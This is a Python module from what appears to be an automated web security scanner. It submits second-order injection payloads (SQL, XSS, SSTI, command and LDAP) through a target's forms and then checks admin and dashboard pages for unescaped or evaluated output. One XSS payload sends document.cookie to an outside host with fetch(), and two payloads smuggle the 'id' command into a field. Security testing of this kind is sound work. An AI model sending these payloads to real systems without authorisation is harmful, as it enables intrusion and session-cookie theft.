"""Second-Order Injection Analyzer — tests for stored payloads that execute in different contexts."""

import json
from agents.analyzers.base_analyzer import BaseAnalyzer


class SecondOrderAnalyzer(BaseAnalyzer):
    name = "Second Order"
    category = "Second Order Injection"

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client()
        test_results = []

        # Payloads designed to trigger in different contexts
        second_order_payloads = [
            # SQL injection stored in profile, triggered in admin view
            ("' OR 1=1--", "Second-Order SQL Injection"),
            # XSS stored in name field, triggered in admin panel
            ('<img src=x onerror="fetch(\'https://phantom-test.com/\'+document.cookie)">', "Stored XSS"),
            # SSTI stored in template context
            ("{{7*7}}", "Second-Order SSTI"),
            # Command injection via filename
            ("; id", "Second-Order Command Injection"),
            ("$(id)", "Second-Order Command Injection"),
            # LDAP injection
            ("*)(objectClass=*", "Second-Order LDAP Injection"),
        ]

        try:
            # Phase 1: Store payloads via input forms
            stored_locations = []

            for form in attack_surface.forms:
                action = form.get("action", "")
                fields = form.get("fields", [])
                if not action or not fields:
                    continue

                full_url = self.build_url(target_url, action)

                for payload, vuln_type in second_order_payloads[:3]:
                    form_data = {}
                    for f in fields:
                        fname = f.get("name", "") if isinstance(f, dict) else str(f)
                        ftype = f.get("type", "text") if isinstance(f, dict) else "text"
                        if ftype in ("hidden", "submit"):
                            continue
                        if "email" in fname.lower():
                            form_data[fname] = f"phantom+{payload[:10]}@test.com"
                        elif "name" in fname.lower() or "title" in fname.lower():
                            form_data[fname] = payload
                        else:
                            form_data[fname] = payload

                    if not form_data:
                        continue

                    await self.emit_attempt(scan_id, action, "POST", "Second Order", payload[:50])

                    resp = await self.safe_post(client, full_url, data=form_data)
                    if resp and resp.status_code in (200, 201, 302, 303):
                        stored_locations.append({
                            "action": action, "payload": payload, "vuln_type": vuln_type,
                        })
                        test_results.append({
                            "endpoint": action, "method": "POST",
                            "payload": payload[:100],
                            "status": resp.status_code,
                            "body_snippet": resp.text[:300],
                            "phase": "store",
                        })

            # Phase 2: Check if stored payloads trigger elsewhere
            # Visit pages where stored data might be rendered
            render_paths = ["/", "/admin", "/dashboard", "/users", "/profile",
                           "/comments", "/reviews", "/messages", "/notifications"]

            for ep in attack_surface.endpoints[:10]:
                path = ep.get("path", "")
                if any(kw in path.lower() for kw in
                       ["admin", "dashboard", "list", "view", "all", "search", "report"]):
                    render_paths.append(path)

            for render_path in list(set(render_paths)):
                full_url = self.build_url(target_url, render_path)
                resp = await self.safe_get(client, full_url)
                if not resp:
                    continue

                body = resp.text

                for stored in stored_locations:
                    payload = stored["payload"]
                    vuln_type = stored["vuln_type"]

                    # Check if payload executed (not just stored)
                    if payload in body:
                        test_results.append({
                            "endpoint": render_path, "method": "GET",
                            "payload": f"Stored payload from {stored['action']} found at {render_path}",
                            "status": resp.status_code,
                            "body_snippet": body[:500],
                            "phase": "trigger",
                            "original_action": stored["action"],
                        })

                        # For XSS: check if it's unescaped
                        if "<" in payload and payload in body:
                            ct = resp.headers.get("content-type", "")
                            if "text/html" in ct:
                                await self.add_finding(state,
                                    "Second-Order XSS", "high",
                                    render_path, "GET",
                                    f"Stored via {stored['action']}: {payload[:50]}",
                                    f"XSS payload stored at {stored['action']} renders unescaped at {render_path}",
                                    "CWE-79", email)

                        # For SSTI: check if evaluated
                        if payload == "{{7*7}}" and "49" in body:
                            await self.add_finding(state,
                                "Second-Order SSTI", "critical",
                                render_path, "GET",
                                f"Stored via {stored['action']}: {{{{7*7}}}}",
                                f"SSTI payload stored at {stored['action']} evaluates to 49 at {render_path}",
                                "CWE-1336", email)

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
